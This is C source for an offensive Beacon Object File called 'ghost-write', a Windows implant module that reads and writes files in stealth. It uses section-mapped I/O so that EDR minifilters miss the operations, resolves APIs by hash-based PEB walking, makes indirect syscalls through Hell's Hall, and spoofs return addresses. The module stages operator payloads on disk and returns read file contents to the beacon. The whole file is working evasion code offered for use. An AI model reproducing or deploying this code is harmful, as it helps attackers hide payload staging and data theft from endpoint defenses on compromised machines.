/*
 * ghost-write -- Section-backed file I/O exploiting the minifilter
 *                paging I/O blind spot for stealthy local file staging.
 *
 * Novel primitive chain:
 *
 *   WRITE: File-backed section mapping converts NtWriteFile IRPs into
 *   NtFlushVirtualMemory paging I/O (IRP_PAGING_IO | IRP_NOCACHE).
 *   Most EDR minifilters skip paging I/O for performance -- the write
 *   bypasses their IRP_MJ_WRITE dispatch routines.
 *
 *   READ: Section-mapped read triggers page faults handled entirely by
 *   the Memory Manager (MmAccessFault).  Zero IRP_MJ_READ events are
 *   generated -- confirmed by Procmon even after cache flush.
 *
 * All NT APIs resolved via PEB walk + DJB2 hash (zero string residue).
 * All syscalls dispatched via Hell's Hall SSN resolution + indirect
 * syscall gadget in ntdll.  Return-address spoofing on all calls
 * except NtCreateFile (11-param, exceeds SCALL10 limit).
 *
 * Args (operator):
 *   1. short:    mode (0=read, 1=write)
 *   2. z-string: file path
 *   3. b-binary: payload data (write mode only)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

/* Pull NTSTATUS definition. */
#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (defined here to avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

typedef struct {
    LARGE_INTEGER EndOfFile;
} BOF_EOF_INFO;

typedef struct {
    LARGE_INTEGER AllocationSize;
    LARGE_INTEGER EndOfFile;
    ULONG         NumberOfLinks;
    BOOLEAN       DeletePending;
    BOOLEAN       Directory;
} BOF_STD_INFO;

/* ======================================================================
 * Constants
 * ====================================================================== */

#define BOF_OBJ_CI              0x00000040u   /* OBJ_CASE_INSENSITIVE  */
#define BOF_FILE_OPEN           1u
#define BOF_FILE_OVERWRITE_IF   5u
#define BOF_FILE_SYNC_NONALERT  0x00000020u   /* FILE_SYNCHRONOUS_IO_NONALERT */
#define BOF_FILE_NON_DIR        0x00000040u   /* FILE_NON_DIRECTORY_FILE */
#define BOF_FILE_STD_INFO_CLS   5u            /* FileStandardInformation */
#define BOF_FILE_EOF_INFO_CLS   20u           /* FileEndOfFileInformation */

#ifndef SEC_COMMIT
#define SEC_COMMIT              0x08000000u
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * Additional DJB2 hash constants (APIs not already in resolve.h)
 * ====================================================================== */

#define H_NtCreateFile           0x15a5ecdbu
#define H_NtOpenFile             0xc29c5019u
#define H_NtSetInformationFile   0x6e88b479u
#define H_NtFlushVirtualMemory   0xf6571d09u
#define H_NtQueryInformationFile 0x4725f863u

/* ======================================================================
 * NtCreateFile has 11 parameters -- exceeds the SCALL10 spoof limit.
 * Dispatch through sc_stub (indirect syscall) without the spoof
 * trampoline.  NtCreateFile fires IRP_MJ_CREATE which is unavoidable
 * and benign, so the absence of return-address spoofing on this
 * single call is acceptable.
 * ====================================================================== */

#if defined(_WIN64) && !defined(TEST)

/* Override syscall.h's ISYSCALL11 (spoof trampoline) with a direct
 * indirect-syscall variant -- NtCreateFile's 11 params exceed SCALL10. */
#undef ISYSCALL11
#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (sc_prepare(e), ((NTSTATUS (*)(ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR))sc_stub)( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11)))

#else  /* TEST or x86 -- direct call to resolved function address */

typedef NTSTATUS (NTAPI *FN_SC_11)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR);

#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    ((FN_SC_11)((e)->fn_addr))( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11))

#endif

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Build NT object path (\??\<dos_path>) from operator-supplied DOS path. */
static int build_nt_path(const char *dos, int dosLen,
                         wchar_t *buf, int bufMax,
                         BOF_USTR *us)
{
    int i, pos = 0;
    if (bufMax < 6) return 0;
    buf[pos++] = L'\\';
    buf[pos++] = L'?';
    buf[pos++] = L'?';
    buf[pos++] = L'\\';
    for (i = 0; i < dosLen && dos[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)dos[i];
    buf[pos] = L'\0';
    us->Length        = (USHORT)(pos * sizeof(wchar_t));
    us->MaximumLength = us->Length + sizeof(wchar_t);
    us->Buffer        = buf;
    return 1;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    short       mode;           /* 0=read, 1=write                     */
    char       *path    = NULL;
    int         pathLen = 0;
    char       *wdata   = NULL; /* write payload (mode 1 only)         */
    int         wdataLen = 0;

    PVOID       ntdll   = NULL;

    /* Syscall entries */
    SC_ENTRY    sc_cf;          /* NtCreateFile                        */
    SC_ENTRY    sc_of;          /* NtOpenFile                          */
    SC_ENTRY    sc_cs;          /* NtCreateSection                     */
    SC_ENTRY    sc_mv;          /* NtMapViewOfSection                  */
    SC_ENTRY    sc_uv;          /* NtUnmapViewOfSection                */
    SC_ENTRY    sc_fv;          /* NtFlushVirtualMemory                */
    SC_ENTRY    sc_si;          /* NtSetInformationFile                */
    SC_ENTRY    sc_qi;          /* NtQueryInformationFile              */
    SC_ENTRY    sc_cl;          /* NtClose                             */

    HANDLE      hFile    = NULL;
    HANDLE      hSec     = NULL;
    PVOID       view     = NULL;
    SIZE_T      viewSz   = 0;
    LARGE_INTEGER secSz;
    NTSTATUS    st;

    wchar_t     ntPath[300];
    BOF_USTR    us;
    BOF_OA      oa;
    BOF_IOSB    iosb;

    /* ---- Null-args guard (COFFLoader passes go(NULL,0)) ------------- */
    if (!args || len < 2) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);
    path = BeaconDataExtract(&parser, &pathLen);

    if (mode == 1) {
        wdata = BeaconDataExtract(&parser, &wdataLen);
        if (!wdata || wdataLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
    }

    if (!path || pathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtCreateFile,           &sc_cf) ||
        !sc_resolve(ntdll, H_NtOpenFile,             &sc_of) ||
        !sc_resolve(ntdll, H_NtCreateSection,        &sc_cs) ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,     &sc_mv) ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection,   &sc_uv) ||
        !sc_resolve(ntdll, H_NtFlushVirtualMemory,   &sc_fv) ||
        !sc_resolve(ntdll, H_NtSetInformationFile,   &sc_si) ||
        !sc_resolve(ntdll, H_NtQueryInformationFile, &sc_qi) ||
        !sc_resolve(ntdll, H_NtClose,                &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Build NT object path (\??\<dos_path>) --------------------- */
    if (!build_nt_path(path, pathLen, ntPath, 300, &us)) {
        BeaconPrintf(CALLBACK_ERROR, "path failed");
        g_init = 0; return;
    }

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length      = sizeof(oa);
    oa.ObjectName  = &us;
    oa.Attributes  = BOF_OBJ_CI;

    /* ================================================================
     * WRITE PATH (mode == 1)
     *
     * NtCreateFile -> NtSetInformationFile(EOF) -> NtCreateSection ->
     * NtMapViewOfSection(RW) -> memcpy -> NtFlushVirtualMemory ->
     * cleanup.
     *
     * IRP_MJ_CREATE fires (unavoidable).
     * IRP_MJ_WRITE fires ONLY via NtFlushVirtualMemory with paging I/O
     * flags (IRP_PAGING_IO | IRP_SYNCHRONOUS_PAGING_IO | IRP_NOCACHE).
     * Most EDR minifilters skip paging I/O for performance.
     * ================================================================ */
    if (mode == 1) {

        /* Step 1: NtCreateFile -- create or overwrite target file. */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL11(&sc_cf,
            &hFile,
            GENERIC_READ | GENERIC_WRITE | SYNCHRONIZE,
            &oa,
            &iosb,
            NULL,                               /* AllocationSize      */
            FILE_ATTRIBUTE_NORMAL,
            0,                                  /* ShareAccess (excl.) */
            BOF_FILE_OVERWRITE_IF,
            BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR,
            NULL,                               /* EaBuffer            */
            0);                                 /* EaLength            */
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* Step 2: Set file size -- NtCreateSection needs non-zero file. */
        {
            BOF_EOF_INFO eof;
            eof.EndOfFile.QuadPart = (LONGLONG)wdataLen;
            bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
            st = ISYSCALL5(&sc_si,
                hFile, &iosb, &eof, sizeof(eof), BOF_FILE_EOF_INFO_CLS);
            if (st != 0) {
                BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
                goto cleanup;
            }
        }

        /* Step 3: NtCreateSection (file-backed, PAGE_READWRITE). */
        secSz.QuadPart = (LONGLONG)wdataLen;
        st = ISYSCALL7(&sc_cs,
            &hSec,
            SECTION_MAP_READ | SECTION_MAP_WRITE,
            NULL,                               /* ObjectAttributes    */
            &secSz,
            PAGE_READWRITE,                     /* SectionPageProt     */
            SEC_COMMIT,
            hFile);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 4: NtMapViewOfSection (RW into own process). */
        view   = NULL;
        viewSz = 0;
        st = ISYSCALL10(&sc_mv,
            hSec,
            (HANDLE)(LONG_PTR)-1,               /* NtCurrentProcess    */
            &view,
            0, 0, NULL,                         /* ZeroBits,Commit,Off */
            &viewSz,
            1,                                  /* ViewShare           */
            0,                                  /* AllocationType      */
            PAGE_READWRITE);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 5: Write data -- pure memory operation, zero IRPs. */
        bof_cpy((volatile BYTE *)view, (const BYTE *)wdata, (SIZE_T)wdataLen);

        /* Step 6: NtFlushVirtualMemory -- dirty pages flushed as paging I/O.
         * Generates IRP_MJ_WRITE with IRP_PAGING_IO | IRP_SYNCHRONOUS_PAGING_IO
         * | IRP_NOCACHE flags.  Minifilters that skip paging I/O never see it. */
        {
            PVOID   fBase = view;
            SIZE_T  fSize = (SIZE_T)wdataLen;
            bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
            st = ISYSCALL4(&sc_fv,
                (HANDLE)(LONG_PTR)-1,           /* NtCurrentProcess    */
                &fBase, &fSize, &iosb);
            if (st != 0) {
                BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
                goto cleanup;
            }
        }

        /* Success -- cleanup and report. */
        ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, view);  view = NULL;
        ISYSCALL1(&sc_cl, hSec);                          hSec = NULL;
        ISYSCALL1(&sc_cl, hFile);                          hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "W %d", wdataLen);
        g_init = 0;
        return;
    }

    /* ================================================================
     * READ PATH (mode == 0)
     *
     * NtOpenFile -> NtQueryInformationFile -> NtCreateSection ->
     * NtMapViewOfSection(RO) -> BeaconOutput -> cleanup.
     *
     * IRP_MJ_CREATE fires (unavoidable).
     * IRP_MJ_READ does NOT fire at all.  Page faults are handled
     * entirely by the Memory Manager (MmAccessFault -> CcMapData /
     * IoPageRead internally), which reads the file without issuing
     * IRP_MJ_READ to the filesystem device stack.
     * ================================================================ */
    {
        LONGLONG fileSize;

        /* Step 1: NtOpenFile (read-only, shared read). */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL6(&sc_of,
            &hFile,
            GENERIC_READ | SYNCHRONIZE,
            &oa,
            &iosb,
            FILE_SHARE_READ,
            BOF_FILE_SYNC_NONALERT | BOF_FILE_NON_DIR);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* Step 2: Query file size via FileStandardInformation. */
        {
            BOF_STD_INFO fsi;
            bof_zero((volatile BYTE *)&fsi, sizeof(fsi));
            bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
            st = ISYSCALL5(&sc_qi,
                hFile, &iosb, &fsi, sizeof(fsi), BOF_FILE_STD_INFO_CLS);
            if (st != 0) {
                BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
                goto cleanup;
            }
            fileSize = fsi.EndOfFile.QuadPart;
        }

        /* Handle empty file. */
        if (fileSize == 0) {
            ISYSCALL1(&sc_cl, hFile); hFile = NULL;
            BeaconPrintf(CALLBACK_OUTPUT, "R 0");
            g_init = 0; return;
        }

        /* BeaconOutput takes int length -- cap at INT_MAX. */
        if (fileSize > 0x7FFFFFFFL) {
            BeaconPrintf(CALLBACK_ERROR, "too large");
            goto cleanup;
        }

        /* Step 3: NtCreateSection (file-backed, PAGE_READONLY). */
        st = ISYSCALL7(&sc_cs,
            &hSec,
            SECTION_MAP_READ,
            NULL,                               /* ObjectAttributes    */
            NULL,                               /* Size from file      */
            PAGE_READONLY,                      /* SectionPageProt     */
            SEC_COMMIT,
            hFile);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 4: NtMapViewOfSection (read-only into own process). */
        view   = NULL;
        viewSz = 0;
        st = ISYSCALL10(&sc_mv,
            hSec,
            (HANDLE)(LONG_PTR)-1,               /* NtCurrentProcess    */
            &view,
            0, 0, NULL,                         /* ZeroBits,Commit,Off */
            &viewSz,
            1,                                  /* ViewShare           */
            0,                                  /* AllocationType      */
            PAGE_READONLY);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
            goto cleanup;
        }

        /* Step 5: Output file data -- page faults only, zero IRP_MJ_READ. */
        BeaconOutput(CALLBACK_OUTPUT, (const char *)view, (int)fileSize);

        /* Success -- cleanup and report. */
        ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, view);  view = NULL;
        ISYSCALL1(&sc_cl, hSec);                          hSec = NULL;
        ISYSCALL1(&sc_cl, hFile);                          hFile = NULL;
        BeaconPrintf(CALLBACK_OUTPUT, "R %lld", fileSize);
        g_init = 0;
        return;
    }

    /* ---- Shared error cleanup -------------------------------------- */
cleanup:
    if (view)  ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, view);
    if (hSec)  ISYSCALL1(&sc_cl, hSec);
    if (hFile) ISYSCALL1(&sc_cl, hFile);
    g_init = 0;

#endif /* _WIN64 */
}
